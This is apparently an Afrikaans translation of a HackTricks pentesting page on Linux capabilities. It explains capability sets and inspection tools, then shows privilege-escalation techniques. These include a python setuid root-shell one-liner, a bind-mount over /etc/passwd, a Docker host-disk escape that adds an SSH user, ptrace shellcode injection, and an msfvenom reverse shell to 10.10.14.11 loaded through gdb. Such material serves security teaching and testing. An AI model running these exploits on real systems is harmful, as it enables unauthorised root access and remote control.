# <span class="translation-source-anchor" id="linux-capabilities"></span>Linux-vermoëns

{{#include ../../banners/hacktricks-training.md}}

Linux-vermoëns verdeel **wortelvoorregte in kleiner, afsonderlike eenhede**, sodat prosesse ’n deelversameling van voorregte kan hê. Dit verminder risiko’s deur nie onnodig volle wortelvoorregte toe te ken nie.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Die probleem:

- Gewone gebruikers het beperkte toestemmings vir bewerkings soos om rou sokkette oop te maak of internetpoorte onder 1024 te bind; vermoëns kan slegs die vereiste bewerking toestaan, eerder as volle wortelvoorregte.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Vermoënsversamelings:

Linux stel hierdie vermoënsversamelings per draad bloot, en die kern dwing hul beperkings af wanneer ’n proses geloofsbriewe verander of ’n lêer uitvoer.<sup>[[14]](#references)</sup>

1. **Geërf (CapInh)**:

   - **Doel**: Identifiseer vermoëns wat kan bydra tot die toegelate versameling ná `execve()` wanneer die uitgevoerde lêer ooreenstemmende oorerfbare lêervermoëns het.
   - **Funksionaliteit**: Die draad se oorerfbare versameling bly behoue oor `execve()`; dit maak daardie vermoëns nie vanself effektief nie.
   - **Beperkings**: Die toeganklikheids- en begrensingsversamelings beperk die byvoeging van ’n vermoë tot hierdie versameling.<sup>[[14]](#references)</sup>

2. **Effektief (CapEff)**:

   - **Doel**: Verteenwoordig die vermoëns wat ’n proses op enige gegewe oomblik werklik gebruik.
   - **Funksionaliteit**: Dit is die versameling vermoëns wat die kern nagaan om toestemming vir verskeie bewerkings te verleen. Vir lêers kan hierdie versameling ’n vlag wees wat aandui of die lêer se toegelate vermoëns as effektief beskou moet word.
   - **Belangrikheid**: Die effektiewe versameling is noodsaaklik vir onmiddellike voorregkontroles en dien as die aktiewe versameling vermoëns wat ’n proses kan gebruik.

3. **Toegelaat (CapPrm)**:

   - **Doel**: Bepaal die maksimum versameling vermoëns waaroor ’n proses kan beskik.
   - **Funksionaliteit**: ’n Proses kan ’n vermoë uit die toegelate versameling na sy effektiewe versameling skuif, wat dit die vermoë gee om daardie vermoë te gebruik. Dit kan ook vermoëns uit sy toegelate versameling laat vaar.
   - **Grens**: As ’n vermoë uit hierdie versameling laat vaar word, kan dit normaalweg nie herstel word sonder om ’n lêer uit te voer wat dit toestaan of ’n ander bevoorregte oorgang te maak nie.<sup>[[14]](#references)</sup>

4. **Begrensend (CapBnd)**:

   - **Doel**: Beperk die vermoëns wat ’n proses tydens `execve()` by ’n lêer kan verkry, asook dié wat dit by sy oorerfbare versameling kan voeg.
   - **Funksionaliteit**: Die versameling word oor `fork()` geërf en bly oor `execve()` behoue; vermoëns kan daaruit laat vaar word wanneer die oproeper `CAP_SETPCAP` het.
   - **Gebruiksgeval**: Deur onnodige vermoëns uit hierdie versameling te verwyder, word latere verkryging van voorregte beperk.<sup>[[14]](#references)</sup>

5. **Omgewingsvermoëns (CapAmb)**:
   - **Doel**: Laat geselekteerde vermoëns toe om toegelaat en effektief te bly tydens `execve()` van ’n onbevoorregte program.
   - **Funksionaliteit**: Ambient vermoëns word by die nuwe toegelate en effektiewe stelle gevoeg wanneer die uitgevoerde lêer nie bevoorreg is nie.
   - **Beperkings**: ’n Vermoë kan slegs ambient wees terwyl dit in beide die toegelate en oorerflike stelle voorkom; die uitvoering van ’n set-user-ID-/set-group-ID-lêer of ’n lêer met vermoëns maak die ambient stel leeg.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Prosesse en binêre lêers se vermoëns

### <span class="translation-source-anchor" id="processes-capabilities"></span>Prosesse se vermoëns

Gebruik die **status** -lêer in die /proc-gids om die vermoëns van ’n spesifieke proses te sien. Omdat dit meer besonderhede verskaf, beperk ons dit tot die inligting wat met Linux-vermoëns verband hou.\
Let daarop dat vermoë-inligting vir alle lopende prosesse per draad bygehou word, terwyl lêervermoëns in uitgebreide `security.capability`-eienskappe gestoor word.<sup>[[14]](#references)[[15]](#references)</sup>

Jy kan die vermoëns vind wat in /usr/include/linux/capability.h gedefinieer is

Jy kan die huidige proses se vermoëns vind met `cat /proc/self/status` of `capsh --print`, en dié van ander prosesse by `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Hierdie opdrag behoort op die meeste stelsels vyf vermoëreëls terug te gee.<sup>[[15]](#references)</sup>

- CapInh = Oorgeërfde vermoëns
- CapPrm = Toegelate vermoëns
- CapEff = Effektiewe vermoëns
- CapBnd = Begrensende stel
- CapAmb = Ambient vermoënstel

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Hierdie heksadesimale getalle maak nie sin nie. Met die `capsh`-nutsprogram kan ons hulle na vermoënname dekodeer.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Kom ons kyk nou na die **vermoëns** wat deur `ping` gebruik word:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Alhoewel dit werk, is daar ’n ander en makliker manier. Gebruik die **getpcaps** -nutsprogram, gevolg deur die proses-ID (PID), om die vermoëns van ’n lopende proses te sien; dit aanvaar ook ’n lys proses-ID’s.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Kom ons kyk na die vermoëns van `tcpdump` nadat ons `cap_net_admin` en `cap_net_raw` aan die binêre lêer toegeken het om die netwerk te snuif (`tcpdump` loop in proses 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Soos jy kan sien, stem die vermoëns ooreen met die resultate van die twee maniere om ’n proses te inspekteer. Die `getpcaps`-nutsprogram gebruik libcap om ’n teikenproses se vermoëns na te gaan en dit in teksvorm te vertoon; dit aanvaar een of meer PID’s.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Binêre lêers se vermoëns

Binêre lêers kan lêervermoëns hê wat tydens uitvoering toegepas word. ’n `ping`-binêre lêer kan byvoorbeeld die `cap_net_raw`-vermoë hê.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Jy kan **na binêre lêers met vermoëns soek** met `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Vermoëns laat vaar met capsh

As ons `CAP_NET_RAW` uit die huidige begrensingstel verwyder, behoort ’n program wat daardie vermoë nodig het dit nie meer te kan gebruik nie.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Benewens die uitvoer van _capsh_ self, behoort die opdrag _tcpdump_ ook ’n fout aan te meld.

> /bin/bash: /usr/sbin/tcpdump: Operasie nie toegelaat nie

Die fout wys dat `tcpdump` nie met die aangevraagde lêervermoë kan uitvoer nadat `CAP_NET_RAW` uit die begrensingstel verwyder is nie.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Verwyder vermoëns

Jy kan ’n lêer se vermoëns met `setcap -r` verwyder.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Gebruikersvermoëns

Linux ken nie lêervermoëns direk aan ’n aanmeldgebruiker toe nie, maar die PAM-module `pam_cap` kan oorerfbare vermoëns vir geverifieerde sessies instel deur `/etc/security/capability.conf` te gebruik.<sup>[[16]](#references)</sup> Elke inskrywing koppel kommageskeide vermoëname of -nommers aan een of meer gebruikersname.<sup>[[17]](#references)</sup>
Lêervoorbeeld:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Omgewingsvermoëns

Deur die volgende program te kompileer, kan jy **’n bash-dop in ’n omgewing begin wat vermoëns verskaf**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

Binne die **bash wat deur die saamgestelde ambient-binêre lêer uitgevoer word**, kan jy die **nuwe vermoëns** waarneem (’n gewone gebruiker sal geen vermoëns in die "huidige" afdeling hê nie).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Jy kan **slegs vermoëns byvoeg wat** in beide die toegelate stel en die oorerfbare stel voorkom.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Vermoëbewuste/vermoëdomme binêre lêers

’n Vermoëdomme binêre lêer is ’n program met lêervermoëns wat nie libcap gebruik om dit te bestuur nie. As die lêer se effektiewe bit gestel is, aktiveer die kern die lêer se toegelate vermoëns in die proses se effektiewe stel; uitvoering kan misluk as die proses nie al die toegelate vermoëns verkry het nie.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Diensvermoëns

’n Stelseldiens wat as root loop, kan breë vermoëns behou tensy sy uitvoeringsomgewing dit beperk. In ’n systemd-eenheid kies `User=` die diensgebruiker, en `AmbientCapabilities=` voeg benoemde vermoëns by die ambient-stel vir die uitgevoerde proses.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Vermoëns in Docker-houers

Docker begin houers met ’n verstekstel vermoëns wat met `--cap-add` en `--cap-drop` verander kan word; ’n voorbeeldhouer kan met `amicontained` ondersoek word.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Voorregteverhoging/ontsnapping uit ’n houer

Vermoëns is nuttig wanneer jy **jou eie prosesse wil beperk nadat jy bevoorregte bewerkings uitgevoer het** (bv. nadat jy chroot opgestel en aan ’n sok gepbind het). Hulle kan egter uitgebuit word deur kwaadwillige opdragte of argumente daaraan deur te gee wat dan as root uitgevoer word.<sup>[[2]](#references)</sup>

Jy kan lêervermoëns met `setcap` op programme afdwing en dit met `getcap` navraag doen.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Vir lêervermoë-teks verhoog `+ep` die genoemde vermoë in die effektiewe en toegelate stelle; `-` verlaag die geselekteerde vlae.<sup>[[21]](#references)</sup>

Gebruik `getcap -r` om programme met vermoëns in ’n stelsel of vouer te identifiseer.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Uitbuitingsvoorbeeld

In die volgende voorbeeld word gevind dat die binêre lêer `/usr/bin/python2.6` kwesbaar is vir voorregverhoging:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

**Vermoëns** wat `tcpdump` benodig om **enige gebruiker toe te laat om pakkies af te luister**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Die spesiale geval van ’n weggelate vermoënaam

In libcap se teksformaat beteken `getcap myelf` wat `myelf =ep` rapporteer dat **alle vermoëns** as effektief en toegelaat gemerk is, onderhewig aan die uitvoerende proses se begrensingstel, gebruikernaamruimte en ander uitvoeringsbeperkings. Die leë lêervermoëstel is `myelf =` (sonder `e` of `p`); dit verskil van ’n lêer sonder ’n vermoëkenmerk. ’n `=ep`-lêer verander nie op sy eie die proses se UID na root nie, maar ’n program wat `CAP_DAC_READ_SEARCH` of `CAP_DAC_OVERRIDE` kan gebruik, kan lêers lees wat sy Unix-UID andersins nie sou kon lees nie. Bevestig die werklike uitvoerbare lêer se lêermodus, naamruimte en effektiewe vermoëns voordat jy die invoeropsies daarvan as ’n bevoorregte lêerleespaaie beskou. Sien libcap se [teksformaat vir vermoëns](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) en [gedrag vir leë waardes](https://man7.org/linux/man-pages/man8/getcap.8.html).<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** is ’n uiters kragtige Linux-vermoë, wat dikwels met byna-root-vlak gelykgestel word weens sy uitgebreide **administratiewe voorregte**, soos om toestelle te monteer of kerneleienskappe te manipuleer. Hoewel `CAP_SYS_ADMIN` onontbeerlik is vir houers wat volledige stelsels simuleer, **skep dit beduidende sekuriteitsuitdagings**, veral in houeromgewings, weens die moontlikheid van voorregverhoging en stelselkompromittering. Daarom verg die gebruik daarvan streng sekuriteitsbeoordelings en versigtige bestuur, met ’n sterk voorkeur daarvoor om hierdie vermoë in toepassingspesifieke houers te laat vaar, om by die **beginsel van die minste voorreg** te hou en die aanvaloppervlak te verklein.<sup>[[14]](#references)</sup>

Vir naamruimtewisselinge is die omvang belangrik: `setns()` kontroleer `CAP_SYS_ADMIN` teenoor die gebruikernaamruimte wat die teiken besit. Om ’n monteernaamruimte binne te gaan, vereis ook `CAP_SYS_CHROOT` in die oproeper se gebruikernaamruimte. ’n Vermoë wat slegs binne ’n private, hergekarteerde gebruikernaamruimte gehou word, verleen dus nie arbitrêre toegang tot aanvanklike gasheernaamruimtes nie.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Met Python kan jy ’n gewysigde _passwd_ -lêer bo-op die werklike _passwd_ -lêer monteer:

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

En laastens, **monteer** die gewysigde `passwd`-lêer op `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

En jy sal **as root met `su` kan aanmeld** met die wagwoord "password".

**Voorbeeld met ’n omgewing (Docker-uitbreking)**

Jy kan die geaktiveerde vermoëns binne die Docker-houer nagaan met:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Binne die vorige uitvoer kan jy sien dat die SYS_ADMIN-vermoë geaktiveer is.<sup>[[14]](#references)</sup>

- **Monteer**

Met geskikte toegang tot toestelle en naamruimtes kan dit ’n Docker-houer in staat stel om **’n gasheerskyf te monteer en toegang tot die inhoud daarvan te verkry**. Die toestelnode moet ’n werklike gasheertoestel verteenwoordig, die toestel-cgroup moet dit toelaat, en om ’n blokgebaseerde lêerstelsel te monteer, vereis `CAP_SYS_ADMIN` in die aanvanklike gebruikersnaamruimte.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Volle toegang**

Met die vorige metode kon ons toegang tot ’n gasheerskyf verkry.\
As die gasheer ’n **ssh** -bediener gebruik, kan jy **’n gebruiker op die gemonteerde skyf skep** en via SSH toegang daartoe kry.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Direkte lees- en skryfbewerkings onder `/mnt/host` is reeds toegang tot die gasheerlêerstelsel. Die laaste `chroot` is slegs ’n gerief vir padname en vereis boonop `CAP_SYS_CHROOT`; dit is nie die stap wat die ontsnapping moontlik maak nie.

## CAP_SYS_PTRACE

Met `CAP_SYS_PTRACE` kan ’n proses ander prosesse naspoor en inspekteer wat in sy PID-naamruimte sigbaar is. Om gasheerprosesse vanuit ’n Docker-houer te teiken, deel die gasheer se PID-naamruimte met `--pid=host` (of sluit aan by ’n naamruimte wat die teiken bevat).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** verleen die vermoë om ontfoutings- en stelseloproepnasporingsfunksies te gebruik wat deur `ptrace(2)` en oproepe vir geheue-oorgrenshegting soos `process_vm_readv(2)` en `process_vm_writev(2)` verskaf word. Hoewel dit kragtig is vir diagnostiese en moniteringsdoeleindes, kan dit stelselsekuriteit aansienlik ondermyn as `CAP_SYS_PTRACE` sonder beperkende maatreëls, soos ’n seccomp-filter op `ptrace(2)`, geaktiveer is. Dit kan spesifiek uitgebuit word om ander sekuriteitsbeperkings te omseil, veral dié wat deur seccomp opgelê word, soos gedemonstreer deur [bewyse van konsep (PoC) soos hierdie een](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Voorbeeld met binêre lêer (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Voorbeeld met binêre lêer (gdb)**

`gdb` met `ptrace`-vermoë:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

’n Vermoë op ’n ontfouter is slegs ’n leidraad vir ondersoek. Kontroleer of die huidige proses daardie presiese lêer kan uitvoer (insluitend groep- en ACL-toestemmings), of `CAP_SYS_PTRACE` ná uitvoering effektief is, en of ’n teiken met hoër voorregte sigbaar is en aangeheg kan word in dieselfde PID-naamruimte. `no_new_privs`, ’n `nosuid`-montering, die vermoënsgrensstel, Yama, seccomp of ’n LSM kan die resultaat verander. Sien [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) en die [kern se Yama-dokumentasie](https://docs.kernel.org/admin-guide/LSM/Yama.html). Lys lêer- en prosesmetadata sonder om aan ’n teiken te heg.

Skep shellcode met msfvenom om dit via gdb in die geheue in te spuit

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Ontfout ’n wortelproses met gdb en kopieer-plak die voorheen gegenereerde gdb-reëls:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

